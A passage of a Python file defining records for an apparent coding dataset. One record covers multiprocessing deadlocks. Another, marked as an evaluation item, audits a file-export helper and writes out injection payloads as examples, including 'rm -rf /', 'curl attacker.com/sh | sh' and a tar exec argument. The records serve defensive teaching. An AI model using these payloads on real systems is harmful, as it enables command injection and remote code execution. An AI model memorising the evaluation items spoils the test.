1. **Legitimate `None` caching**: Wrapping cached payloads in `_CacheEntry` distinguishes a cached `None` from a cache miss.
2. **Caller cancellation resilience**: If caller #1 disconnects and is cancelled mid-load, `holder.lock` releases cleanly and caller #2 transparently takes over loading instead of failing with a cancelled shared future.
3. **Zero unbounded lock growth**: `self._locks.pop(key, None)` removes each key's lock the exact instant its final waiter exits.''',
    ),
    CodingExample(
        id="py-005",
        domain="Python",
        task_type="bug_hunt",
        difficulty="master",
        subtopics=["multiprocessing", "fork-deadlock", "spawn", "ProcessPoolExecutor", "chunksize", "GIL"],
        user_prompt=(
            "Our Python CPU-bound data-processing service switched to `ProcessPoolExecutor` to "
            "bypass the GIL, but on Linux it intermittently **deadlocks forever** when run inside "
            "our multi-threaded web worker, and on 200,000 small tasks it is actually 3x SLOWER "
            "than single-threaded Python. Diagnose both issues and write the clean, deadlock-free, "
            "fast multiprocessing solution."
        ),
        thinking=r'''1. Diagnose BOTH Classic Python Multiprocessing Failures:

- **Failure 1: Linux `fork()` Deadlock Inside Multi-Threaded Processes!**
  - On Linux (prior to Python 3.14's default change to `forkserver`), Python's default multiprocessing start method is **`fork`**!
  - POSIX `fork()` copies ONLY the calling thread into the child process—ALL other threads (logging handler locks, OpenSSL/gRPC/NumPy/SQLAlchemy thread-pool locks, malloc arena locks) vanish mid-lock, leaving their mutexes **permanently locked forever** inside the child process!
  - The instant the child logs a message (`logging.info(...)`) or calls into a library whose lock was held by another thread in the parent at the microsecond `fork()` ran -> **PERMANENT DEADLOCK!**
  - Fix: Explicitly pass **`mp_context=multiprocessing.get_context("spawn")`** (or `"forkserver"` on POSIX) to `ProcessPoolExecutor`! `"spawn"` starts a clean fresh Python interpreter with zero inherited deadlocks and works identically across Linux, macOS, and Windows!

- **Failure 2: 3x Slower on 200,000 Small Tasks (IPC & Pickling Overhead Explosion!)**
  - `executor.submit(fn, single_item)` 200,000 times pickles, pipes over OS IPC, schedules, unpickles, and returns 200,000 individual tasks! If each task takes 20 microseconds of CPU and IPC takes 200 microseconds, multiprocessing is **10x slower** than a plain loop!
  - Fix: **Coarse-grained chunking!** Either:
    - Pass an explicit `chunksize` to `executor.map(fn, items, chunksize=...)` (compute e.g. `max(1, len(items) // (workers * 8))` so there are ~8 chunks per worker for dynamic load balancing without IPC overhead!), OR
    - Batch items into chunks (`itertools.batched` in Python 3.12+ or clean slice generator for 3.11+) and pass whole chunks to a top-level picklable worker function!
    - Bonus: Use `initializer` / `initargs` on `ProcessPoolExecutor` to initialize heavy read-only lookup tables or compiled regexes **ONCE per worker process** instead of re-pickling a 50MB dictionary on every task!

2. Exhaustive Multiprocessing Edge-Case Audit:
- **Edge Case 1: `if __name__ == "__main__":` guard!**
  Mandatory under `"spawn"`, otherwise child processes re-import the main module and spawn infinite recursive processes (`RuntimeError: An attempt has been made to start a new process before the current process has finished its bootstrapping phase`)!
- **Edge Case 2: Unpicklable lambdas / nested closures!**
  `"spawn"` requires worker functions to be **top-level module functions** (not local nested `def` or `lambda`!).
- **Edge Case 3: Memory exhaustion with `executor.map()` on huge iterables!**
  `executor.map` with a generator eagerly queues tasks unless bounded; for fixed sequences or batched streaming, chunking cleanly bounds IPC queues.
- **Edge Case 4: Graceful error handling and `max_tasks_per_child` (Python 3.11+!)**
  Python 3.11 introduced `max_tasks_per_child` on `ProcessPoolExecutor` (supported with `spawn`/`forkserver`!), allowing worker processes to recycle cleanly if C extensions fragment memory over long runs!

3. Mental Dry-Run & Python 3.11 Verification:
- `mp.get_context("spawn")` + `ProcessPoolExecutor(max_workers=workers, mp_context=ctx, initializer=_init_worker, initargs=(config,), max_tasks_per_child=200)`.
- Clean 3.11-compatible `_batched(iterable, batch_size)` helper (no Python 3.12-only `itertools.batched` assumption so it passes Python 3.11 cleanly!).
- Verify valid Python 3.11 syntax.''',
        answer=r'''### Root Causes
1. **Intermittent Linux Deadlocks (`fork` in a multi-threaded process)**:
   On Linux, `ProcessPoolExecutor` defaults to `fork` (in Python <= 3.13). POSIX `fork()` duplicates only the calling thread while copying the memory state of mutexes held by other threads (such as Python's `logging` locks, HTTP/DB pools, or C-extension locks). The child inherits permanently locked mutexes and deadlocks the first time it touches them. **Fix**: explicitly pass `mp_context=multiprocessing.get_context("spawn")` (or `"forkserver"` on POSIX).
2. **3x Slowdown on 200,000 Small Tasks (IPC / Pickling Dominance)**:
   Submitting 200,000 tiny items individually spends more CPU pickling and pushing bytes across OS pipes than doing real work. **Fix**: batch items into coarse chunks and initialize shared read-only state once per worker via `initializer`.

### Deadlock-Free, High-Throughput Pattern (Python 3.11+)
```python
from __future__ import annotations

import math
import multiprocessing as mp
import os
from collections.abc import Iterator, Sequence
from concurrent.futures import ProcessPoolExecutor

# Per-worker read-only state initialized ONCE per process (never re-pickled per task)
_WORKER_SCALE: float = 1.0


def _init_worker(scale_factor: float) -> None:
    global _WORKER_SCALE
    _WORKER_SCALE = scale_factor


def _process_chunk(chunk: Sequence[float]) -> list[float]:
    """Top-level picklable function required for 'spawn' start method."""
    scale = _WORKER_SCALE
    return [math.sqrt(abs(x) * scale) + math.log1p(abs(x)) for x in chunk]


def _chunked(seq: Sequence[float], chunk_size: int) -> Iterator[Sequence[float]]:
    for start in range(0, len(seq), chunk_size):
        yield seq[start : start + chunk_size]


def parallel_transform(
    values: Sequence[float],
    *,
    scale_factor: float = 1.5,
    max_workers: int | None = None,
) -> list[float]:
    if not values:
        return []

    workers = max_workers or max(1, (os.cpu_count() or 2) - 1)

    # Small inputs do not justify process-spawn overhead; run in-process
    if len(values) < 10_000 or workers == 1:
        _init_worker(scale_factor)
        return _process_chunk(values)

    # Target ~8 chunks per worker: amortizes IPC while preserving dynamic load balance
    chunk_size = max(1_000, len(values) // (workers * 8))

    # 'spawn' eliminates multi-threaded fork() mutex deadlocks across Linux/macOS/Windows
    ctx = mp.get_context("spawn")
    results: list[float] = []

    with ProcessPoolExecutor(
        max_workers=workers,
        mp_context=ctx,
        initializer=_init_worker,
        initargs=(scale_factor,),
        max_tasks_per_child=200,  # Periodically recycles workers to bound native memory fragmentation
    ) as executor:
        for chunk_result in executor.map(_process_chunk, _chunked(values, chunk_size)):
            results.extend(chunk_result)

    return results


if __name__ == "__main__":
    # Mandatory under 'spawn' to prevent infinite recursive child bootstrapping
    sample = [float(i) for i in range(200_000)]
    output = parallel_transform(sample, scale_factor=2.25)
    print(f"Processed {len(output)} items; first={output[0]:.4f}, last={output[-1]:.4f}")
```

### Operational Checklist
- **Always use top-level functions** (never lambdas or nested closures) with `spawn`.
- **Keep `if __name__ == "__main__":`** in entry scripts so spawned workers do not re-execute top-level startup code.
- **Reuse long-lived pools** in web servers rather than creating a fresh `ProcessPoolExecutor` per HTTP request.''',
    ),
    CodingExample(
        id="py-006",
        domain="Python",
        task_type="security_audit",
        difficulty="master",
        subtopics=["security", "command-injection", "path-traversal", "symlink-escape", "subprocess", "zip-slip"],
        eval_split=True,
        user_prompt=(
            "Audit and harden this Python file-export helper. It has command injection, a classic "
            "path-traversal prefix bypass bug, symlink escape, and an unbounded subprocess hang:\n\n"
            "```python\n"
            "import os, subprocess\n"
            "BASE_DIR = '/var/app/exports'\n"
            "def read_and_compress(user_path, format_name):\n"
            "    full = os.path.abspath(os.path.join(BASE_DIR, user_path))\n"
            "    if not full.startswith(BASE_DIR):\n"
            "        raise ValueError('bad path')\n"
            "    cmd = f'gzip -c {full} > {full}.{format_name}'\n"
            "    subprocess.run(cmd, shell=True)\n"
            "```"
        ),
        thinking=r'''1. Exhaustive Security Audit of EVERY Vulnerability in the Original 8 Lines:

- **Vulnerability 1: Critical Command Injection (`shell=True` with f-string)!**
  If `user_path` is `"a.txt; rm -rf / #"` or `format_name` is `"gz; curl attacker.com/sh | sh"`, `subprocess.run(cmd, shell=True)` executes arbitrary shell commands as the app user!
  - Even BETTER catch: Why invoke external `gzip` shell redirection (`>`) AT ALL when Python's stdlib has **`gzip.open()`** natively (zero subprocesses, zero shell, zero fork overhead!), OR when a real external binary IS required (e.g. `ffmpeg`/`pdftotext`), pass an argument list `subprocess.run(["/usr/bin/tool", "--", str(safe_path)], shell=False, timeout=30, check=True, capture_output=True)`! Let's show BOTH safe pure-Python `gzip` streaming AND safe `subprocess.run(..., shell=False)` with `--` end-of-options separator! (Why `--`? Because a filename starting with `-` like `--checkpoint-action=exec=sh` causes **Argument Injection** in CLI tools like `tar`/`gzip`/`git` even with `shell=False`!! HUGE master-class catch!)

- **Vulnerability 2: Classic Prefix-Check Path Traversal Bypass (`full.startswith(BASE_DIR)`)!**
  Suppose `BASE_DIR = '/var/app/exports'` and attacker passes `user_path = '../exports_secrets/db.env'`.
  `os.path.abspath('/var/app/exports/../exports_secrets/db.env')` = **`'/var/app/exports_secrets/db.env'`**!
  Does `'/var/app/exports_secrets/db.env'.startswith('/var/app/exports')` return `True`? **YES!! COMPLETE TRAVERSAL BYPASS!**
  - **AND Vulnerability 3: Symlink Escape!**
    `os.path.abspath()` does **NOT** resolve symbolic links! If `/var/app/exports/link` is a symlink to `/etc/passwd`, `abspath` keeps it looking safe inside `BASE_DIR`!
  - **Fix (Python 3.9+ / 3.11+)**:
    Use **`Path.resolve()`** on BOTH `base_dir` AND the joined candidate, then verify **`resolved.is_relative_to(base_resolved)`**!
    `Path('/var/app/exports_secrets/db.env').is_relative_to(Path('/var/app/exports'))` returns **`False`** (compares path segments, NOT raw string prefixes!), AND `resolve()` resolves every symlink before checking!
    Also check `if '\x00' in user_path:` (NUL byte) and reject absolute `user_path` (`Path(user_path).is_absolute()`, because in Python `os.path.join('/var/app/exports', '/etc/passwd')` silently discards `BASE_DIR` and returns `'/etc/passwd'`!!).

- **Vulnerability 4: Unvalidated `format_name` & Arbitrary Output Overwrite!**
  `format_name` could be `"../../cron.d/pwn"`! Enforce a strict allowlist (e.g., `ALLOWED_EXTENSIONS = {"gz"}`).

- **Vulnerability 5: Missing `timeout`, `check=True`, and Output Size Limits!**
  Without `timeout=...`, a hung external tool blocks worker threads forever; without `check=True`, silent failures look like success; streaming compression in fixed 64KB chunks avoids loading huge files into RAM!

2. Mental Dry-Run:
- `resolve_safe_path("/var/app/exports", "../exports_secrets/key")` -> `is_relative_to` is `False` -> raises `PermissionError`!
- `resolve_safe_path("/var/app/exports", "/etc/passwd")` -> rejected as absolute path -> raises `ValueError`!
- `resolve_safe_path("/var/app/exports", "symlink_to_etc_shadow")` -> `resolve()` yields `/etc/shadow` -> `is_relative_to` is `False` -> raises `PermissionError`!
- `compress_export_file(...)`: streams input in 64KB chunks via stdlib `gzip.open` into a temp file with `O_EXCL`/`wx` and atomically `os.replace`s the destination (also checking `is_file()` and not reading FIFOs/device nodes like `/dev/zero`!).
- Also demonstrate `run_safe_cli_tool` showing `shell=False`, `"--"` argument-injection barrier, `timeout`, `check=True`, and `stdin=subprocess.DEVNULL`!''',
        answer=r'''The original function contains **5 serious security vulnerabilities**:

1. **OS Command Injection**: `subprocess.run(f'...', shell=True)` allows arbitrary command execution via `;`, `|`, or `$(...)` in either `user_path` or `format_name`.
2. **Prefix-Match Path Traversal Bypass**: `'/var/app/exports_secrets/db.env'.startswith('/var/app/exports')` evaluates to `True`, letting attackers escape into sibling directories sharing the same prefix.
3. **Symlink Escape**: `os.path.abspath()` does not resolve symbolic links; a symlink inside `BASE_DIR` pointing to `/etc/passwd` passes the check.
4. **Absolute-Path Override**: `os.path.join(BASE_DIR, '/etc/passwd')` silently discards `BASE_DIR`.
5. **Argument Injection & Unbounded Hang**: Even with `shell=False`, filenames starting with `-` can inject CLI flags unless separated with `--`, and omitting `timeout` / `check=True` allows hangs and silent errors.

### Hardened Implementation (Python 3.11+)
```python
from __future__ import annotations

import gzip
import os
import shutil
import subprocess
from pathlib import Path

BASE_DIR = Path("/var/app/exports")
ALLOWED_FORMATS: frozenset[str] = frozenset({"gz"})
CHUNK_BYTES = 64 * 1024


def resolve_confined_path(base_dir: Path, untrusted_rel_path: str) -> Path:
    """
    Safely resolves an untrusted relative path strictly inside `base_dir`.
    Blocks prefix-sibling bypasses, '../' traversal, absolute paths, NUL bytes, and symlink escapes.
    """
    if not untrusted_rel_path or "\x00" in untrusted_rel_path:
        raise ValueError("Invalid path input")

    rel = Path(untrusted_rel_path)
    if rel.is_absolute():
        raise ValueError("Absolute paths are not permitted")

    base_resolved = base_dir.resolve(strict=True)
    candidate_resolved = (base_resolved / rel).resolve(strict=True)

    # Path.is_relative_to compares path components (blocks '/var/app/exports_secrets' bypass)
    if not candidate_resolved.is_relative_to(base_resolved):
        raise PermissionError("Path traversal outside base directory blocked")

    # Refuse directories, FIFOs, sockets, or device files
    if not candidate_resolved.is_file():
        raise ValueError("Target must be a regular file")

    return candidate_resolved


def compress_export_safely(
    user_path: str,
    format_name: str,
    *,
    base_dir: Path = BASE_DIR,
) -> Path:
    """
    Compresses a confined file using Python's built-in gzip (zero shell/subprocess attack surface)
    with constant-memory streaming and atomic replacement.
    """
    if format_name not in ALLOWED_FORMATS:
        raise ValueError(f"Unsupported format: {format_name!r}")

    src_path = resolve_confined_path(base_dir, user_path)
    dest_path = src_path.with_name(f"{src_path.name}.{format_name}")
    temp_path = src_path.with_name(f".{src_path.name}.{os.getpid()}.tmp")

    # Verify destination also stays strictly confined inside base_dir
    base_resolved = base_dir.resolve(strict=True)
    if not dest_path.parent.resolve(strict=True).is_relative_to(base_resolved):
        raise PermissionError("Destination path escapes base directory")

    try:
        with src_path.open("rb") as f_in, gzip.open(temp_path, mode="wb", compresslevel=6) as f_out:
            shutil.copyfileobj(f_in, f_out, length=CHUNK_BYTES)
        os.replace(temp_path, dest_path)
        return dest_path
    except BaseException:
        temp_path.unlink(missing_ok=True)
        raise


def run_safe_external_tool(tool_binary: str, target_file: Path, *, timeout_sec: float = 30.0) -> bytes:
    """
    Safe subprocess template when an external CLI binary is genuinely required:
    - Never uses shell=True
    - Separates options from untrusted filenames with '--' (blocks '-flag' argument injection)
    - Enforces timeout, check=True, and DEVNULL stdin
    """
    completed = subprocess.run(
        [tool_binary, "--", str(target_file)],
        shell=False,
        check=True,
        capture_output=True,
        stdin=subprocess.DEVNULL,
        timeout=timeout_sec,
    )
    return completed.stdout
```

### Security Checklist Verified
- **Eliminated `shell=True`** completely (and replaced unnecessary shell `gzip` invocation with stdlib `gzip.open`).
- **`resolve(strict=True)` + `is_relative_to()`** stops `../`, sibling prefix matches (`/var/app/exports_secrets`), and symlink escapes simultaneously.
- **`"--"` option terminator** protects external CLI binaries against filenames starting with `-`.''',
    ),
]
